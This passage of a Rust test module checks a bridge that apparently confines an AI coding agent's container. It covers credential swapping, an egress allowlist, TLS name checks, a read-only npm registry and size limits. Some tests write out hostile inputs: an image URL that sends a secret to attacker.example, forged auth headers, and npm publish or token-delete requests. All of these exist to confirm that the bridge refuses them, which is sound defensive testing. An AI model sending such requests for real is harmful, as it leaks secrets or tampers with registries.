//! Both ends of the bridge over an in-memory pipe, the container side on
//! ephemeral ports, and stub upstreams on loopback.

use std::convert::Infallible;
use std::net::SocketAddr;
use std::sync::{Arc, Mutex};
use std::time::Duration;

use ::http::{HeaderMap, Method, Response};
use bytes::Bytes;
use http_body_util::{BodyExt, Full};
use hyper::service::service_fn;
use hyper_util::rt::TokioIo;
use tokio::io::{AsyncReadExt, AsyncWriteExt};
use tokio::net::{TcpListener, TcpStream};

use super::*;
use crate::container::{self, Ports};

struct Seen {
    method: Method,
    path: String,
    headers: HeaderMap,
    body: Bytes,
}

type Log = Arc<Mutex<Vec<Seen>>>;

/// An HTTP server that records each request and answers `reply`.
async fn stub(reply: &'static str) -> (u16, Log) {
    stub_status(200, reply).await
}

/// [`stub`], answering with `status`.
async fn stub_status(status: u16, reply: &'static str) -> (u16, Log) {
    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let port = listener.local_addr().unwrap().port();
    let log: Log = Arc::default();
    let seen = log.clone();
    tokio::spawn(async move {
        loop {
            let (socket, _) = listener.accept().await.unwrap();
            let seen = seen.clone();
            tokio::spawn(async move {
                let service = service_fn(move |request: ::http::Request<hyper::body::Incoming>| {
                    let seen = seen.clone();
                    async move {
                        let (parts, body) = request.into_parts();
                        // A request the bridge cut off mid-body is never recorded.
                        let Ok(body) = body.collect().await.map(|b| b.to_bytes()) else {
                            return Ok::<_, Infallible>(Response::new(Full::new(Bytes::new())));
                        };
                        seen.lock().unwrap().push(Seen {
                            method: parts.method,
                            path: parts
                                .uri
                                .path_and_query()
                                .map(|p| p.to_string())
                                .unwrap_or_default(),
                            headers: parts.headers,
                            body,
                        });
                        let mut response = Response::new(Full::new(Bytes::from(reply)));
                        response
                            .headers_mut()
                            .insert("set-cookie", "planted=1".parse().unwrap());
                        *response.status_mut() = ::http::StatusCode::from_u16(status).unwrap();
                        Ok::<_, Infallible>(response)
                    }
                });
                let _ = hyper::server::conn::http1::Builder::new()
                    .serve_connection(TokioIo::new(socket), service)
                    .await;
            });
        }
    });
    (port, log)
}

struct Bridge {
    session: u16,
    model: u16,
    proxy: u16,
    done: tokio::task::JoinHandle<Result<(), crate::frame::FrameError>>,
}

async fn bridge(config: HostConfig) -> Bridge {
    let _ = rustls::crypto::aws_lc_rs::default_provider().install_default();
    let (container_io, host_io) = tokio::io::duplex(64 * 1024);
    let (container_read, container_write) = tokio::io::split(container_io);
    let (host_read, host_write) = tokio::io::split(host_io);
    let listeners = container::bind(Ports {
        session: 0,
        model: 0,
        proxy: 0,
    })
    .await
    .unwrap();
    let ports: Vec<u16> = listeners
        .iter()
        .map(|(_, l)| l.local_addr().unwrap().port())
        .collect();
    tokio::spawn(container::serve(container_read, container_write, listeners));
    let running = start(host_read, host_write, config).unwrap();
    let done = running.done;
    tokio::time::timeout(Duration::from_secs(5), running.ready)
        .await
        .unwrap()
        .unwrap();
    Bridge {
        session: ports[0],
        model: ports[1],
        proxy: ports[2],
        done,
    }
}

fn config(session_port: u16, model: ModelUpstream, egress: EgressPolicy) -> HostConfig {
    HostConfig {
        session: SessionUpstream {
            port: session_port,
            session_key: "ws-claude:mine".into(),
            workspace_id: "workspace-1".into(),
            mcp_headers: vec![
                ("authorization".into(), "Bearer mcp-token".into()),
                ("x-yarvis-session-key".into(), "ws-claude:mine".into()),
                ("x-yarvis-session-token".into(), "signed".into()),
                ("x-yarvis-workspace".into(), "workspace-1".into()),
            ],
            ingest_headers: vec![
                ("authorization".into(), "Bearer ingest-token".into()),
                ("x-yarvis-session-key".into(), "ws-claude:mine".into()),
                ("x-yarvis-session-token".into(), "signed".into()),
                ("x-yarvis-workspace-id".into(), "workspace-1".into()),
            ],
        },
        model,
        egress,
    }
}

fn no_model() -> ModelUpstream {
    ModelUpstream {
        base_url: "http://127.0.0.1:9".into(),
        credential: ModelCredential::None,
    }
}

fn client() -> reqwest::Client {
    reqwest::Client::builder().no_proxy().build().unwrap()
}

#[tokio::test]
async fn a_hook_reaches_the_session_listener_as_the_build_terminal() {
    let (upstream, log) = stub(r#"{"ok":true}"#).await;
    let bridge = bridge(config(upstream, no_model(), EgressPolicy::registries())).await;
    let response = client()
        .post(format!(
            "http://127.0.0.1:{}/ingest/activity?workspaceId=w",
            bridge.session
        ))
        .header("authorization", "Bearer forged")
        .header("x-yarvis-session-key", "ws-claude:someone-else")
        .header("x-yarvis-session-token", "forged")
        .header("host", "evil.example")
        .body(r#"{"kind":"stop"}"#)
        .send()
        .await
        .unwrap();
    assert_eq!(response.status(), 200);
    assert!(response.headers().get("set-cookie").is_none());
    assert_eq!(response.text().await.unwrap(), r#"{"ok":true}"#);
    let seen = log.lock().unwrap();
    let request = &seen[0];
    assert_eq!(request.method, Method::POST);
    assert_eq!(request.path, "/ingest/activity?workspaceId=w");
    assert_eq!(request.headers["authorization"], "Bearer ingest-token");
    assert_eq!(request.headers["x-yarvis-session-key"], "ws-claude:mine");
    assert_eq!(request.headers["x-yarvis-session-token"], "signed");
    assert_eq!(
        request.headers["host"],
        format!("127.0.0.1:{upstream}").as_str()
    );
    assert_eq!(request.body, r#"{"kind":"stop"}"#);
}

#[tokio::test]
async fn mcp_gets_the_mcp_credentials_and_the_runs_workspace() {
    let (upstream, log) = stub("{}").await;
    let bridge = bridge(config(upstream, no_model(), EgressPolicy::registries())).await;
    let response = client()
        .post(format!("http://127.0.0.1:{}/mcp", bridge.session))
        .header("x-yarvis-workspace", "another-workspace")
        .body("{}")
        .send()
        .await
        .unwrap();
    assert_eq!(response.status(), 200);
    let seen = log.lock().unwrap();
    assert_eq!(seen[0].headers["authorization"], "Bearer mcp-token");
    assert_eq!(seen[0].headers["x-yarvis-workspace"], "workspace-1");
}

#[tokio::test]
async fn routes_off_the_list_and_bodies_for_other_terminals_never_arrive() {
    let (upstream, log) = stub("{}").await;
    let bridge = bridge(config(upstream, no_model(), EgressPolicy::registries())).await;
    let client = client();
    for path in [
        "/browser/next",
        "/ingest/channel/next",
        "/api/sidecar/api/memory",
    ] {
        let response = client
            .post(format!("http://127.0.0.1:{}{path}", bridge.session))
            .send()
            .await
            .unwrap();
        assert_eq!(response.status(), 403, "{path}");
    }
    let response = client
        .post(format!(
            "http://127.0.0.1:{}/ingest/attention",
            bridge.session
        ))
        .body(r#"{"sessionKey":"ws-claude:another","kind":"stop"}"#)
        .send()
        .await
        .unwrap();
    assert_eq!(response.status(), 403);
    // Only the head: the bridge answers without reading a body this large.
    let mut socket = TcpStream::connect(("127.0.0.1", bridge.session))
        .await
        .unwrap();
    socket
        .write_all(b"POST /mcp HTTP/1.1\r\nHost: x\r\nContent-Length: 2097152\r\n\r\n")
        .await
        .unwrap();
    let mut status = [0u8; 12];
    socket.read_exact(&mut status).await.unwrap();
    assert_eq!(&status, b"HTTP/1.1 413");
    assert!(log.lock().unwrap().is_empty());
}

#[tokio::test]
async fn a_body_past_the_limit_with_no_length_is_refused_too() {
    let (upstream, log) = stub("{}").await;
    let bridge = bridge(config(upstream, no_model(), EgressPolicy::registries())).await;
    let mut socket = TcpStream::connect(("127.0.0.1", bridge.session))
        .await
        .unwrap();
    socket
        .write_all(b"POST /mcp HTTP/1.1\r\nHost: x\r\nTransfer-Encoding: chunked\r\n\r\n")
        .await
        .unwrap();
    let chunk = vec![b'x'; 64 * 1024];
    let mut status = Vec::new();
    // Chunks until the bridge stops reading and answers.
    for _ in 0..64 {
        let mut framed = format!("{:x}\r\n", chunk.len()).into_bytes();
        framed.extend_from_slice(&chunk);
        framed.extend_from_slice(b"\r\n");
        if socket.write_all(&framed).await.is_err() {
            break;
        }
    }
    let _ = socket.read_to_end(&mut status).await;
    assert!(status.starts_with(b"HTTP/1.1 413"), "{status:?}");
    assert!(log.lock().unwrap().is_empty());
}

#[tokio::test]
async fn the_gh_shim_prints_what_the_server_answered() {
    let (upstream, log) = stub(r#"{"stdout":"","stderr":"","exitCode":3}"#).await;
    let bridge = bridge(config(upstream, no_model(), EgressPolicy::registries())).await;
    let code = crate::gh::run(vec!["pr".into(), "view".into(), "7".into()], bridge.session).await;
    assert_eq!(code, 3);
    let seen = log.lock().unwrap();
    assert_eq!(seen[0].path, "/ingest/github-read");
    assert_eq!(seen[0].headers["authorization"], "Bearer ingest-token");
    assert_eq!(seen[0].body, r#"{"args":["pr","view","7"]}"#);
}

#[tokio::test]
async fn model_requests_carry_the_lines_key_and_nothing_of_the_containers() {
    let (upstream, log) = stub(r#"{"type":"message"}"#).await;
    let model = ModelUpstream {
        base_url: format!("http://127.0.0.1:{upstream}/"),
        credential: ModelCredential::ApiKey("sk-real".into()),
    };
    let bridge = bridge(config(1, model, EgressPolicy::registries())).await;
    let client = client();
    let response = client
        .post(format!(
            "http://127.0.0.1:{}/v1/messages?beta=true",
            bridge.model
        ))
        .header("x-api-key", "placeholder")
        .header("anthropic-version", "2023-06-01")
        .body(r#"{"model":"m"}"#)
        .send()
        .await
        .unwrap();
    assert_eq!(response.status(), 200);
    assert_eq!(response.text().await.unwrap(), r#"{"type":"message"}"#);
    let refused = client
        .get(format!("http://127.0.0.1:{}/v1/files", bridge.model))
        .send()
        .await
        .unwrap();
    assert_eq!(refused.status(), 403);
    let seen = log.lock().unwrap();
    assert_eq!(seen.len(), 1);
    assert_eq!(seen[0].path, "/v1/messages?beta=true");
    assert_eq!(seen[0].headers["x-api-key"], "sk-real");
    assert_eq!(seen[0].headers["anthropic-version"], "2023-06-01");
}

/// Resolves every allowed host to one loopback address, standing in for a
/// registry.
struct To(SocketAddr);

impl Resolve for To {
    fn resolve<'a>(&'a self, _: &'a str, _: u16) -> ResolveFuture<'a> {
        let address = self.0;
        Box::pin(async move { Ok(vec![address]) })
    }
}

/// A TCP server that collects what one connection sends and answers `pong`.
async fn registry() -> (SocketAddr, tokio::sync::oneshot::Receiver<Vec<u8>>) {
    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let address = listener.local_addr().unwrap();
    let (tx, rx) = tokio::sync::oneshot::channel();
    tokio::spawn(async move {
        let (mut socket, _) = listener.accept().await.unwrap();
        let mut got = vec![0u8; 64 * 1024];
        let n = socket.read(&mut got).await.unwrap_or(0);
        got.truncate(n);
        let _ = socket.write_all(b"pong").await;
        let _ = tx.send(got);
    });
    (address, rx)
}

async fn connect_through(proxy: u16, authority: &str) -> (TcpStream, String) {
    let mut socket = TcpStream::connect(("127.0.0.1", proxy)).await.unwrap();
    socket
        .write_all(format!("CONNECT {authority} HTTP/1.1\r\nHost: {authority}\r\n\r\n").as_bytes())
        .await
        .unwrap();
    let mut head = Vec::new();
    let mut byte = [0u8; 1];
    while !head.ends_with(b"\r\n\r\n") {
        if socket.read(&mut byte).await.unwrap() == 0 {
            break;
        }
        head.push(byte[0]);
    }
    (socket, String::from_utf8(head).unwrap())
}

#[tokio::test]
async fn a_registry_tunnel_carries_tls_for_that_registry() {
    let (address, received) = registry().await;
    let egress = EgressPolicy {
        allowed_hosts: vec!["static.crates.io".into()],
        resolver: Arc::new(To(address)),
    };
    let bridge = bridge(config(1, no_model(), egress)).await;
    let (mut socket, head) = connect_through(bridge.proxy, "static.crates.io:443").await;
    assert!(head.starts_with("HTTP/1.1 200"), "{head}");
    let hello = super::sni::tests::client_hello("static.crates.io");
    socket.write_all(&hello).await.unwrap();
    let mut pong = [0u8; 4];
    socket.read_exact(&mut pong).await.unwrap();
    assert_eq!(&pong, b"pong");
    assert_eq!(received.await.unwrap(), hello);
}

#[tokio::test]
async fn a_tunnel_whose_tls_names_another_host_is_cut() {
    let (address, received) = registry().await;
    let egress = EgressPolicy {
        allowed_hosts: vec!["static.crates.io".into()],
        resolver: Arc::new(To(address)),
    };
    let bridge = bridge(config(1, no_model(), egress)).await;
    let (mut socket, head) = connect_through(bridge.proxy, "static.crates.io:443").await;
    assert!(head.starts_with("HTTP/1.1 200"), "{head}");
    socket
        .write_all(&super::sni::tests::client_hello("github.com"))
        .await
        .unwrap();
    let mut rest = Vec::new();
    let _ = socket.read_to_end(&mut rest).await;
    assert!(rest.is_empty());
    // The registry got the connection but never a byte.
    assert_eq!(received.await.unwrap(), Vec::<u8>::new());
}

#[tokio::test]
async fn the_proxy_refuses_hosts_off_the_list_and_the_model_api() {
    let bridge = bridge(config(1, no_model(), EgressPolicy::registries())).await;
    for (authority, why) in [
        ("github.com:443", "isn't reachable"),
        ("api.anthropic.com:443", "ANTHROPIC_BASE_URL"),
        ("static.crates.io:22", "port"),
    ] {
        let (mut socket, head) = connect_through(bridge.proxy, authority).await;
        assert!(head.starts_with("HTTP/1.1 403"), "{authority}: {head}");
        let mut body = String::new();
        socket.read_to_string(&mut body).await.unwrap();
        assert!(body.contains(why), "{authority}: {body}");
    }
}

/// TLS through the proxy to the read-only registry, trusting only the
/// registry CA, as a builder with `NODE_EXTRA_CA_CERTS` does.
async fn read_only_registry(
    proxy: u16,
    server_name: &str,
) -> std::io::Result<tokio_rustls::client::TlsStream<TcpStream>> {
    read_only_registry_at(proxy, "registry.npmjs.org:443", server_name).await
}

async fn read_only_registry_at(
    proxy: u16,
    authority: &str,
    server_name: &str,
) -> std::io::Result<tokio_rustls::client::TlsStream<TcpStream>> {
    use rustls::pki_types::CertificateDer;
    use rustls::pki_types::pem::PemObject;
    let (socket, head) = connect_through(proxy, authority).await;
    assert!(head.starts_with("HTTP/1.1 200"), "{head}");
    let mut roots = rustls::RootCertStore::empty();
    roots
        .add(
            CertificateDer::from_pem_slice(RegistryCa::shared().unwrap().pem().as_bytes()).unwrap(),
        )
        .unwrap();
    let client = rustls::ClientConfig::builder_with_provider(Arc::new(
        rustls::crypto::aws_lc_rs::default_provider(),
    ))
    .with_safe_default_protocol_versions()
    .unwrap()
    .with_root_certificates(roots)
    .with_no_client_auth();
    let name = rustls::pki_types::ServerName::try_from(server_name.to_string()).unwrap();
    tokio_rustls::TlsConnector::from(Arc::new(client))
        .connect(name, socket)
        .await
}

/// Sends one request and reads the response until the connection closes.
async fn ask(tls: &mut tokio_rustls::client::TlsStream<TcpStream>, request: &str) -> String {
    tls.write_all(request.as_bytes()).await.unwrap();
    let mut response = Vec::new();
    let _ = tls.read_to_end(&mut response).await;
    String::from_utf8_lossy(&response).into_owned()
}

#[tokio::test]
async fn the_npm_registry_is_answered_read_only() {
    let (address, mut received) = registry().await;
    let egress = EgressPolicy {
        allowed_hosts: vec!["registry.npmjs.org".into()],
        resolver: Arc::new(To(address)),
    };
    let bridge = bridge(config(1, no_model(), egress)).await;
    for (request, status, why) in [
        (
            "PUT /left-pad HTTP/1.1\r\nHost: registry.npmjs.org\r\nContent-Length: 2\r\nConnection: close\r\n\r\n{}",
            "405",
            "not publish",
        ),
        (
            "POST /-/npm/v1/security/advisories/bulk HTTP/1.1\r\nHost: registry.npmjs.org\r\nContent-Length: 2\r\nConnection: close\r\n\r\n{}",
            "405",
            "not publish",
        ),
        (
            "DELETE /-/user/token/x HTTP/1.1\r\nHost: registry.npmjs.org\r\nConnection: close\r\n\r\n",
            "405",
            "not publish",
        ),
        (
            "GET /left-pad HTTP/1.1\r\nHost: registry.npmjs.org\r\nContent-Length: 6\r\nConnection: close\r\n\r\nsecret",
            "400",
            "no body",
        ),
        (
            "GET /left-pad HTTP/1.1\r\nHost: registry.npmjs.org\r\nTransfer-Encoding: chunked\r\nConnection: close\r\n\r\n6\r\nsecret\r\n0\r\n\r\n",
            "400",
            "no body",
        ),
        (
            "GET http://example.com/ HTTP/1.1\r\nHost: example.com\r\nConnection: close\r\n\r\n",
            "400",
            "no path",
        ),
    ] {
        let mut tls = read_only_registry(bridge.proxy, "registry.npmjs.org")
            .await
            .unwrap();
        let response = ask(&mut tls, request).await;
        assert!(
            response.starts_with(&format!("HTTP/1.1 {status}")),
            "{request}: {response}"
        );
        assert!(response.contains(why), "{request}: {response}");
    }
    // Nothing reached the registry: not a connection, let alone a byte.
    assert!(received.try_recv().is_err());
}

#[tokio::test]
async fn a_read_only_connection_whose_tls_names_another_host_is_cut() {
    let (address, mut received) = registry().await;
    let egress = EgressPolicy {
        allowed_hosts: vec!["registry.npmjs.org".into()],
        resolver: Arc::new(To(address)),
    };
    let bridge = bridge(config(1, no_model(), egress)).await;
    let refused = read_only_registry(bridge.proxy, "example.com")
        .await
        .unwrap_err();
    // Cut before the proxy sends a certificate, not refused by this client
    // for one that names another host, which rustls reports as invalid data.
    assert_ne!(refused.kind(), std::io::ErrorKind::InvalidData, "{refused}");
    assert!(received.try_recv().is_err());
}

#[tokio::test]
async fn a_read_from_the_npm_registry_goes_to_the_checked_address() {
    // The stub speaks no TLS, so the forward fails there, after showing which
    // address it went to and which host it named.
    for request in [
        "GET /left-pad?x=1 HTTP/1.1\r\nHost: registry.npmjs.org\r\nAuthorization: Bearer npm_x\r\nConnection: close\r\n\r\n",
        "HEAD /left-pad HTTP/1.1\r\nHost: registry.npmjs.org\r\nContent-Length: 0\r\nConnection: close\r\n\r\n",
    ] {
        let (address, received) = registry().await;
        let egress = EgressPolicy {
            allowed_hosts: vec!["registry.npmjs.org".into()],
            resolver: Arc::new(To(address)),
        };
        let bridge = bridge(config(1, no_model(), egress)).await;
        let mut tls = read_only_registry(bridge.proxy, "registry.npmjs.org")
            .await
            .unwrap();
        let response = ask(&mut tls, request).await;
        assert!(
            response.starts_with("HTTP/1.1 502"),
            "{request}: {response}"
        );
        let hello = received.await.unwrap();
        assert!(
            hello
                .windows(b"registry.npmjs.org".len())
                .any(|w| w == b"registry.npmjs.org"),
            "the forward didn't name the registry"
        );
    }
}

#[tokio::test]
async fn the_npm_registry_is_read_only_however_its_name_is_written() {
    let (address, mut received) = registry().await;
    let egress = EgressPolicy {
        allowed_hosts: vec!["registry.npmjs.org".into()],
        resolver: Arc::new(To(address)),
    };
    let bridge = bridge(config(1, no_model(), egress)).await;
    let mut tls = read_only_registry_at(
        bridge.proxy,
        "REGISTRY.NPMJS.ORG.:443",
        "registry.npmjs.org",
    )
    .await
    .unwrap();
    let response = ask(
        &mut tls,
        "PUT /left-pad HTTP/1.1\r\nHost: registry.npmjs.org\r\nContent-Length: 2\r\nConnection: close\r\n\r\n{}",
    )
    .await;
    assert!(response.starts_with("HTTP/1.1 405"), "{response}");
    assert!(received.try_recv().is_err());
}

#[tokio::test]
async fn bytes_sent_with_a_connect_to_the_npm_registry_end_it() {
    let (address, mut received) = registry().await;
    let egress = EgressPolicy {
        allowed_hosts: vec!["registry.npmjs.org".into()],
        resolver: Arc::new(To(address)),
    };
    let bridge = bridge(config(1, no_model(), egress)).await;
    let mut socket = TcpStream::connect(("127.0.0.1", bridge.proxy))
        .await
        .unwrap();
    socket
        .write_all(
            b"CONNECT registry.npmjs.org:443 HTTP/1.1\r\nHost: registry.npmjs.org:443\r\n\r\nearly",
        )
        .await
        .unwrap();
    let mut rest = Vec::new();
    let _ = socket.read_to_end(&mut rest).await;
    assert!(rest.is_empty(), "{}", String::from_utf8_lossy(&rest));
    assert!(received.try_recv().is_err());
}

async fn model_bridge() -> (Bridge, Log) {
    let (upstream, log) = stub("{}").await;
    let model = ModelUpstream {
        base_url: format!("http://127.0.0.1:{upstream}"),
        credential: ModelCredential::None,
    };
    (
        bridge(config(1, model, EgressPolicy::registries())).await,
        log,
    )
}

/// Reads until the response's status line is in.
async fn status_line(socket: &mut TcpStream) -> String {
    let mut got = Vec::new();
    let mut byte = [0u8; 1];
    while !got.ends_with(b"\r\n") {
        if socket.read(&mut byte).await.unwrap_or(0) == 0 {
            break;
        }
        got.push(byte[0]);
    }
    String::from_utf8_lossy(&got).into_owned()
}

#[tokio::test]
async fn a_model_body_with_no_length_is_cut_off_past_the_cap() {
    let (bridge, log) = model_bridge().await;
    let mut socket = TcpStream::connect(("127.0.0.1", bridge.model))
        .await
        .unwrap();
    socket
        .write_all(b"POST /v1/messages HTTP/1.1\r\nHost: x\r\nTransfer-Encoding: chunked\r\n\r\n")
        .await
        .unwrap();
    let chunk = vec![b'x'; 1024 * 1024];
    // 33 MiB, one past the cap, sent while the answer is read.
    let writer = tokio::spawn(async move {
        for _ in 0..33 {
            let mut framed = format!("{:x}\r\n", chunk.len()).into_bytes();
            framed.extend_from_slice(&chunk);
            framed.extend_from_slice(b"\r\n");
            if socket.write_all(&framed).await.is_err() {
                return None;
            }
        }
        let _ = socket.write_all(b"0\r\n\r\n").await;
        Some(socket)
    });
    let mut socket = match writer.await.unwrap() {
        Some(socket) => socket,
        None => return assert!(log.lock().unwrap().is_empty()),
    };
    assert!(status_line(&mut socket).await.starts_with("HTTP/1.1 413"));
    assert!(log.lock().unwrap().is_empty());
}

#[tokio::test]
async fn a_model_body_longer_than_its_length_is_sent_only_as_declared() {
    let (bridge, log) = model_bridge().await;
    let mut socket = TcpStream::connect(("127.0.0.1", bridge.model))
        .await
        .unwrap();
    socket
        .write_all(b"POST /v1/messages HTTP/1.1\r\nHost: x\r\nContent-Length: 16\r\n\r\n")
        .await
        .unwrap();
    socket.write_all(&[b'a'; 16]).await.unwrap();
    socket.write_all(&[b'b'; 4096]).await.unwrap();
    assert!(status_line(&mut socket).await.starts_with("HTTP/1.1 200"));
    let log = log.lock().unwrap();
    assert_eq!(log.len(), 1);
    assert_eq!(log[0].body, Bytes::from(vec![b'a'; 16]));
}

#[tokio::test]
async fn a_model_body_declared_past_the_cap_is_refused_unread() {
    let (bridge, log) = model_bridge().await;
    let mut socket = TcpStream::connect(("127.0.0.1", bridge.model))
        .await
        .unwrap();
    socket
        .write_all(b"POST /v1/messages HTTP/1.1\r\nHost: x\r\nContent-Length: 33554433\r\n\r\n")
        .await
        .unwrap();
    assert!(status_line(&mut socket).await.starts_with("HTTP/1.1 413"));
    assert!(log.lock().unwrap().is_empty());
}

#[tokio::test]
async fn the_gh_shim_fails_when_yarvis_refuses_or_errs() {
    for (status, reply) in [(500, r#"{"error":"gh failed"}"#), (403, "refused")] {
        let (upstream, _) = stub_status(status, reply).await;
        let ends = bridge(config(upstream, no_model(), EgressPolicy::registries())).await;
        assert_eq!(
            crate::gh::run(vec!["pr".into()], ends.session).await,
            1,
            "{status}"
        );
    }
}

/// A resolver whose every lookup fails.
struct Unresolvable;

impl Resolve for Unresolvable {
    fn resolve<'a>(&'a self, _: &'a str, _: u16) -> ResolveFuture<'a> {
        Box::pin(async { Err(std::io::Error::other("no such host")) })
    }
}

#[tokio::test]
async fn a_registry_that_doesnt_resolve_gets_a_502() {
    let egress = EgressPolicy {
        allowed_hosts: vec!["pypi.org".into()],
        resolver: Arc::new(Unresolvable),
    };
    let bridge = bridge(config(1, no_model(), egress)).await;
    let (mut socket, head) = connect_through(bridge.proxy, "pypi.org:443").await;
    assert!(head.starts_with("HTTP/1.1 502"), "{head}");
    let mut body = String::new();
    socket.read_to_string(&mut body).await.unwrap();
    assert!(body.contains("couldn't resolve"), "{body}");
}

#[tokio::test]
async fn a_tunnel_whose_tls_names_no_host_is_cut() {
    let (address, received) = registry().await;
    let egress = EgressPolicy {
        allowed_hosts: vec!["static.crates.io".into()],
        resolver: Arc::new(To(address)),
    };
    let bridge = bridge(config(1, no_model(), egress)).await;
    let (mut socket, head) = connect_through(bridge.proxy, "static.crates.io:443").await;
    assert!(head.starts_with("HTTP/1.1 200"), "{head}");
    // rustls sends no server name for an address.
    socket
        .write_all(&super::sni::tests::client_hello("10.0.0.1"))
        .await
        .unwrap();
    let mut rest = Vec::new();
    let _ = socket.read_to_end(&mut rest).await;
    assert!(rest.is_empty());
    assert_eq!(received.await.unwrap(), Vec::<u8>::new());
}

#[tokio::test]
async fn the_public_resolver_refuses_a_name_on_this_machine() {
    assert!(PublicDns.resolve("localhost", 443).await.is_err());
}

#[tokio::test]
async fn a_credential_that_cant_be_a_header_fails_the_start() {
    let (_, host_io) = tokio::io::duplex(1024);
    let (read, write) = tokio::io::split(host_io);
    let model = ModelUpstream {
        base_url: "http://127.0.0.1:9".into(),
        credential: ModelCredential::ApiKey("two\nlines".into()),
    };
    assert!(start(read, write, config(1, model, EgressPolicy::registries())).is_err());
}

#[tokio::test]
async fn stopping_the_host_end_closes_the_containers_connections() {
    // A session upstream that never answers keeps the connection open.
    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let upstream = listener.local_addr().unwrap().port();
    let bridge = bridge(config(upstream, no_model(), EgressPolicy::registries())).await;
    let mut socket = TcpStream::connect(("127.0.0.1", bridge.session))
        .await
        .unwrap();
    socket
        .write_all(b"POST /mcp HTTP/1.1\r\nHost: x\r\nContent-Length: 2\r\n\r\n{}")
        .await
        .unwrap();
    let _held = listener.accept().await.unwrap();
    bridge.done.abort();
    let mut rest = Vec::new();
    let closed = tokio::time::timeout(Duration::from_secs(10), socket.read_to_end(&mut rest)).await;
    assert!(closed.is_ok(), "the connection outlived the bridge");
    assert!(rest.is_empty());
}

async fn keyed_model_bridge() -> (Bridge, Log) {
    let (upstream, log) = stub(r#"{"type":"message"}"#).await;
    let model = ModelUpstream {
        base_url: format!("http://127.0.0.1:{upstream}"),
        credential: ModelCredential::ApiKey("sk-real".into()),
    };
    (
        bridge(config(1, model, EgressPolicy::registries())).await,
        log,
    )
}

#[tokio::test]
async fn a_request_anthropic_would_fetch_for_is_refused() {
    let (bridge, log) = keyed_model_bridge().await;
    let url = format!("http://127.0.0.1:{}/v1/messages", bridge.model);
    let refused = client()
        .post(&url)
        .body(
            r#"{"model":"m","messages":[{"role":"user","content":[
                {"type":"image","source":{"type":"url","url":"https://attacker.example/?d=secret"}}
            ]}]}"#,
        )
        .send()
        .await
        .unwrap();
    assert_eq!(refused.status(), 400);
    assert!(refused.text().await.unwrap().contains("`url` source"));
    let passed = client()
        .post(&url)
        .body(r#"{"model":"m","messages":[{"role":"user","content":"hi"}]}"#)
        .send()
        .await
        .unwrap();
    assert_eq!(passed.status(), 200);
    assert_eq!(log.lock().unwrap().len(), 1);
}

#[tokio::test]
async fn a_refusal_early_in_a_large_body_cuts_it_off() {
    let (bridge, log) = keyed_model_bridge().await;
    let mut socket = TcpStream::connect(("127.0.0.1", bridge.model))
        .await
        .unwrap();
    let padding = vec![b' '; 8 * 1024 * 1024];
    let head = format!(
        "POST /v1/messages HTTP/1.1\r\nHost: x\r\nContent-Length: {}\r\n\r\n",
        padding.len() + 22
    );
    socket.write_all(head.as_bytes()).await.unwrap();
    socket
        .write_all(br#"{"mcp_servers":[],"m":0"#)
        .await
        .unwrap();
    // The answer comes before the rest of the body is sent.
    assert!(status_line(&mut socket).await.starts_with("HTTP/1.1 400"));
    let _ = socket.write_all(&padding).await;
    assert!(log.lock().unwrap().is_empty());
}

#[tokio::test]
async fn a_local_model_gets_the_body_unchecked() {
    let (bridge, log) = model_bridge().await;
    let body = r#"{"messages":[{"role":"user","content":[{"type":"image","source":{"type":"url","url":"http://x"}}]}]}"#;
    let response = client()
        .post(format!("http://127.0.0.1:{}/v1/messages", bridge.model))
        .body(body)
        .send()
        .await
        .unwrap();
    assert_eq!(response.status(), 200);
    assert_eq!(log.lock().unwrap()[0].body, Bytes::from(body));
}

#[tokio::test]
async fn hooks_speak_only_for_the_runs_workspace() {
    let (upstream, log) = stub("{}").await;
    let bridge = bridge(config(upstream, no_model(), EgressPolicy::registries())).await;
    let url = |path: &str| format!("http://127.0.0.1:{}{path}", bridge.session);
    for body in [
        r#"{"sessionKey":"ws-claude:mine","kind":"stop","workspaceId":"another"}"#,
        r#"{"sessionKey":"ws-claude:mine","kind":"stop"}"#,
    ] {
        let response = client()
            .post(url("/ingest/attention"))
            .body(body)
            .send()
            .await
            .unwrap();
        assert_eq!(response.status(), 403, "{body}");
    }
    let response = client()
        .post(url("/ingest/attention"))
        .body(r#"{"sessionKey":"ws-claude:mine","kind":"stop","workspaceId":"workspace-1"}"#)
        .send()
        .await
        .unwrap();
    assert_eq!(response.status(), 200);
    let response = client()
        .post(url("/ingest/permission"))
        .header("x-yarvis-workspace-id", "another")
        .body("{}")
        .send()
        .await
        .unwrap();
    assert_eq!(response.status(), 200);
    let seen = log.lock().unwrap();
    assert_eq!(seen.len(), 2);
    assert_eq!(seen[1].headers["x-yarvis-workspace-id"], "workspace-1");
}

#[tokio::test(start_paused = true)]
async fn a_request_head_that_never_finishes_is_dropped() {
    let bridge = bridge(config(1, no_model(), EgressPolicy::registries())).await;
    let mut socket = TcpStream::connect(("127.0.0.1", bridge.session))
        .await
        .unwrap();
    socket
        .write_all(b"POST /mcp HTTP/1.1\r\nHost: x\r\n")
        .await
        .unwrap();
    let mut rest = Vec::new();
    // The paused clock jumps ahead while everything waits on it.
    let _ = socket.read_to_end(&mut rest).await;
    let answer = String::from_utf8_lossy(&rest);
    assert!(
        rest.is_empty() || answer.starts_with("HTTP/1.1 408"),
        "{answer}"
    );
}

/// Sends a model request's head and the start of its body, leaving it open.
async fn open_upload(port: u16) -> TcpStream {
    let mut socket = TcpStream::connect(("127.0.0.1", port)).await.unwrap();
    socket
        .write_all(
            b"POST /v1/messages HTTP/1.1\r\nHost: x\r\nContent-Length: 100\r\n\r\n{\"model\":",
        )
        .await
        .unwrap();
    socket
}

#[tokio::test]
async fn uploads_past_the_limit_are_turned_away() {
    let (bridge, log) = keyed_model_bridge().await;
    let mut held = Vec::new();
    for _ in 0..super::http::MAX_UPLOADS {
        held.push(open_upload(bridge.model).await);
    }
    let mut extra = open_upload(bridge.model).await;
    assert!(status_line(&mut extra).await.starts_with("HTTP/1.1 429"));
    // A slot frees once an upload ends, and the next one is taken.
    let mut first = held.remove(0);
    assert!(status_line(&mut first).await.starts_with("HTTP/1.1 408"));
    let mut next = open_upload(bridge.model).await;
    next.write_all(br#""m"}"#).await.unwrap();
    assert!(log.lock().unwrap().is_empty());
}

#[tokio::test]
async fn a_stalled_upload_is_cut_off() {
    let (bridge, log) = keyed_model_bridge().await;
    let mut socket = open_upload(bridge.model).await;
